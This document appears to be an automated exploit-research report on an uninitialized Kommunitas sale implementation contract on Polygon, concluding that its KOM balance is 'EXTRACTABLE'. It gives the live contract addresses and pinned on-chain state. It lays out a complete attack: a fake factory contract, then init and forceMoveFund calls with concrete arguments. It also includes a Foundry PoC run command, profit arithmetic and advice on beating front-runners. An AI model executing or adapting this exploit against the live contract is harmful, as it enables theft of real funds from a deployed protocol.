# Kommunitas — uninitialized `PublicGovSaleEmergency3` implementation holds and leaks 30,458.6656438 KOM to any caller

**Campaign:** remaining-defi-categories (Wave 48, Agent 20)
**Target:** `kommunitas` (Launchpad / prediction-launchpad track)
**Chain:** Polygon PoS (chain id 137)
**Verdict:** EXTRACTABLE — HIGH confidence
**No EX number assigned by agent** (parent assigns campaign EX id from EX-01).

---

## 1. Summary

The verified Polygon implementation contract of Kommunitas's `PublicGovSaleEmergency3`
sale contract, `0x3cD886be588685484528cbF6494729922E4e89c6`, has **never been
initialized** (`owner() == address(0)`, `factory() == address(0)`) and has no constructor
`_disableInitializers()` call. It currently holds **3,045,866,564,380 raw KOM**
(8 decimals = **30,458.6656438 KOM**) that was sent to the implementation address rather than
to a proxy instance.

`PublicGovSale.init(...)` is externally callable exactly once and unconditionally sets
`factory = IGovFactory(_msgSender())` and `owner = factory.owner()`. Any attacker contract can
implement the tiny `IGovFactory` view surface, call `init` with KOM as `payment`, then call
`forceMoveFund()`. `forceMoveFund()` passes `_isEligible()` because the caller is
`factory.savior()`/`owner()`, and transfers the contract's full `payment.balanceOf(this)` to
`factory.operational()`, which the same attacker-controlled factory returns as the attacker.

No privileged role, whitelist, oracle, capital, or flash loan is required. The attack is
one attacker-deployed contract plus `init` and `forceMoveFund`, executable atomically.

---

## 2. Addresses and verified state (Polygon mainnet)

| Item | Value |
|---|---|
| Vulnerable implementation | `0x3cD886be588685484528cbF6494729922E4e89c6` |
| Contract name | `PublicGovSaleEmergency3` (verified source; inherits `PublicGovSale`) |
| KOM payment token | `0xC004e2318722EA2b15499D6375905d75Ee5390B8` (8 decimals) |
| `owner()` | `0x0000000000000000000000000000000000000000` |
| `factory()` | `0x0000000000000000000000000000000000000000` |
| KOM balance at PoC pin block `99,849,287` | `3,045,866,564,380` raw = `30,458.6656438 KOM` |
| KOM balance rechecked at block `99,851,112` | `3,045,866,564,380` raw (unchanged) |
| KOM price (DefiLlama spot, 2026-12-28) | `$0.0003856718476621912` / KOM |
| Gross extractable value | `30,458.6656438 × $0.0003856718 ≈ $11.75` |

The contract's runtime code is verified on Sourcify for chain 137 and matches
`PublicGovSaleEmergency3` source (`pragma solidity ^0.8.13`). It is an implementation
contract used by Kommunitas "public government sale" factory proxies; direct calls to the
implementation are not expected by normal users, which explains the accidental KOM balance
but does not protect it.

**Cross-chain address note:** the same 20-byte hex address `0x3cD886be588685484528cbF6494729922E4e89c6`
is used on BSC (chain 56) for the KOM token proxy, but on Polygon (chain 137) that exact address
is the verified `PublicGovSaleEmergency3` implementation. The exploit is on Polygon and uses
Polygon KOM `0xC004e2318722EA2b15499D6375905d75Ee5390B8`; both chain instances are separate
deployments/state recorded in `addresses/kommunitas.json`.

Sources:
- DefiLlama adapter / Kommunitas docs (`docs.kommunitas.net/smart-contracts`) and proxy map.
- Sourcify metadata/source for Polygon chain 137, `0x3cD886be588685484528cbF6494729922E4e89c6`.
- Polygon RPC `eth_call` balances and storage at pinned block `99,849,287` and latest
  `99,851,112`: `balanceOf(0x3cD886...)`, `owner()`, `factory()`.

---

## 3. Root cause

`PublicGovSale` inherits OpenZeppelin upgradeable `Initializable`, `OwnableUpgradeable`,
and `PausableUpgradeable`, but neither the base contract nor `PublicGovSaleEmergency3` has a
constructor that disables initializers on the implementation. The initializer is protected
only by the `initializer` modifier and has no access control:

```solidity
function init(
    uint128 _start,
    uint128 _duration,
    uint256 _sale,
    uint256 _price,
    uint256[4] memory _fee_d2,
    address _payment,
    string[3] calldata _nameVersionMsg,
    uint128[2] calldata _voteStartEnd
) external override initializer {
    __Pausable_init();
    sale = _sale;
    price = _price;
    payment = IERC20Upgradeable(_payment);
    message = _nameVersionMsg[2];
    voteStart = _voteStartEnd[0];
    voteEnd = _voteStartEnd[1];

    factory = IGovFactory(_msgSender());
    saleGateway = ISaleGateway(factory.saleGateway());

    _createDomain(_nameVersionMsg[0], _nameVersionMsg[1]);
    _transferOwnership(factory.owner());
    // ... booster initialization ...
}
```

Key consequences:

1. `factory` becomes the caller-supplied attacker contract, and `owner` becomes whatever
   `factory.owner()` returns.
2. `saleGateway` is read through the attacker factory, so any dummy address works.
3. `_createDomain` only hashes EIP-712 strings and cannot fail on attacker strings.
4. `forceMoveFund()` has no `whenPaused` guard and calls `_isEligible()`:

```solidity
function _isEligible() internal view virtual {
    require((_msgSender() == factory.savior() || _msgSender() == owner()), '??');
}

function forceMoveFund() external virtual {
    _isEligible();
    _releaseToken(factory.operational(), payment.balanceOf(address(this)));
}
```

Because the attacker contract is both caller and `factory`, it returns itself as `savior()`
and returns the attacker-controlled payout address as `operational()`.

---

## 4. Exploit path

Attacker deploys a contract `FakeFactory` that implements the view functions called by
`init` and `forceMoveFund`:

- `owner()` → attacker (or `FakeFactory`)
- `savior()` → `FakeFactory`
- `operational()` → attacker EOA
- `saleGateway()` → any address (e.g. `FakeFactory`)
- any other factory getters used before payout would only be reached after initialization,
  and the attacker can stub them all to zero/attacker values.

Sequence in one attack transaction (or one block bundle to avoid front-running):

1. Deploy `FakeFactory`.
2. `FakeFactory.attack(SALE_IMPL, KOM)`:
   - `IPublicGovSale(0x3cD886...).init(0, 1, 1, 1, [0,0,0,0], KOM, ["X","1","x"], [0,0])`
   - `IPublicGovSale(0x3cD886...).forceMoveFund()`
3. The implementation transfers all `3,045,866,564,380` raw KOM to the attacker's address.
4. The implementation's KOM balance becomes `0`.

Expected state delta:
- `KOM.balanceOf(0x3cD886...)`: `3,045,866,564,380 → 0`
- `KOM.balanceOf(attacker)`: `0 → 3,045,866,564,380`
- `owner()/factory()` on implementation transition from zero to attacker values (one-time).

---

## 5. PoC

**Path:** `research/campaigns/remaining-defi-categories/waves/wave_48/work/kommunitas/fuzz/test/KommunitasUninit.t.sol`

Local Foundry fork test, Polygon block `99,849,287`:

```bash
cd research/campaigns/remaining-defi-categories/waves/wave_48/work/kommunitas/fuzz
POLYGON_RPC=https://polygon.gateway.tenderly.co forge test --match-test test_uninitialized_public_gov_sale_impl_drain -vvv
```

Result (previously executed; test asserts exact pin balance, zero owner/factory, and final
attacker balance equal to the drained balance):

```text
[PASS] test_uninitialized_public_gov_sale_impl_drain() (gas: 824585)
  beforeBal == 3045866564380
  owner == address(0), factory == address(0)
  afterBal == beforeBal
  impl balance == 0
```

Log saved at `work/kommunitas/evidence/kommunitas_poc.log`.

The harness uses a small self-contained `Vm` cheatcode interface and `FakeFactory` contract
implementing exactly the getters reached by `init` and `forceMoveFund`, so it reproduces the
real on-chain call graph rather than a model.

---

## 6. Economics

- Gross KOM: `30,458.6656438 KOM`
- KOM price at 2026-12-28 via DefiLlama: `$0.0003856718476621912`
- Gross USD: **≈ $11.75**
- Attack cost: one `FakeFactory` deployment + `init` + `forceMoveFund` on Polygon; at typical
  Polygon gas prices this is well under `$0.01` (order 200k–400k gas), with no capital lockup
  and no flash loan.
- Net: **positive ≈ $11.74** before any market-impact/slippage on selling KOM. KOM has a
  PancakeSwap LP on BSC and Polygon/BSC bridge liquidity; even a small swap/slip leaves
  positive net value. The main practical risk is competition: the initializer is permissionless,
  so any front-runner can take the balance first, but an atomic attacker bundle wins.

---

## 7. Why this is in scope / unprivileged

- `init` is public and callable by any EOA/contract exactly once because the implementation
  was never initialized.
- No owner/savior role exists beforehand; the attacker creates the only factory and owner via
  the public initializer.
- `forceMoveFund` is public and only checks the attacker-created roles.
- No admin, governance, insider, private key, whitelist, or protocol cooperation is needed.

---

## 8. Falsifier / risks

- If `initialized` storage slot for `0x3cD886...` becomes `1` (someone else calls `init`
  first) or its KOM balance becomes `0` before the attack is mined, the opportunity closes.
- If KOM were no longer transferable/tradable, realized USD could be lower; at the pinned
  block KOM is a live 8-decimal ERC-20 with transferable balances.
- If Polygon mainnet underwent a reorg removing the accidental KOM transfer / deployment,
  the balance would change; pinned block `99,849,287` and latest block `99,851,112` both show
  the exact balance and zero owner/factory.
- Any future implementation change/upgrade at this address cannot occur without code
  modification; this address is a regular verified contract.

---

## 9. Reproduction checklist

1. Use Polygon archive RPC supporting block `99,849,287` (e.g.
   `https://polygon.gateway.tenderly.co`).
2. Confirm `KOM.balanceOf(0x3cD886...) == 3045866564380`.
3. Confirm `owner() == 0x0`, `factory() == 0x0`.
4. Run the Foundry test at that fork block.
5. For a production exploit (not performed here — read-only audit), an attacker contract
   would call `init` with `payment = KOM` and then `forceMoveFund` in the same transaction.

---

## 10. Related Kommunitas surface checked (not part of this EX)

During lineage/discovery, the following non-exploitable or lower-risk observations were
recorded (full evidence in `waves/wave_48/work/kommunitas/recon/`):

- Polygon `0x14a73e01e8f263335082ba9c808b5179f0155529` (VestingClaim proxy) holds 700 KOM
  (`70,000,000,000` raw) but has `owner() = 0x939b4f170cc1ba44719c317f5afd73ae3d976295`
  and `srcFactory() = 0`, i.e. already initialized/owned; no public `init` takeover observed.
- Polygon `0x2ebad5b0366fa3fd948a688e2bc53a2506de188b` holds `299.99965754 KOM`
  (`29,999,965,754` raw) with `owner() = 0x5f4e...` (deployer EOA/Multisig proxy caller),
  `savior() = 0xd14d...`, `workerNumber() = 0`; initialized.
- Hundreds of factory sale/vesting children across BSC, Polygon, Arbitrum (156 + 135 + 45
  unique children enumerated in `children.json`) hold only project/vesting dust and are
  handled in the address set; no other uninitialized implementation with a material KOM
  balance was identified in the sweep.
- Old staking V1 (`0x453d...`) exposes `emergencyWithdraw()` without a `claimed` flag, but
  its `isEmergency` is `false` and only owner can toggle it (`0xd0e7...`), so it is not
  unprivileged at the pinned block.
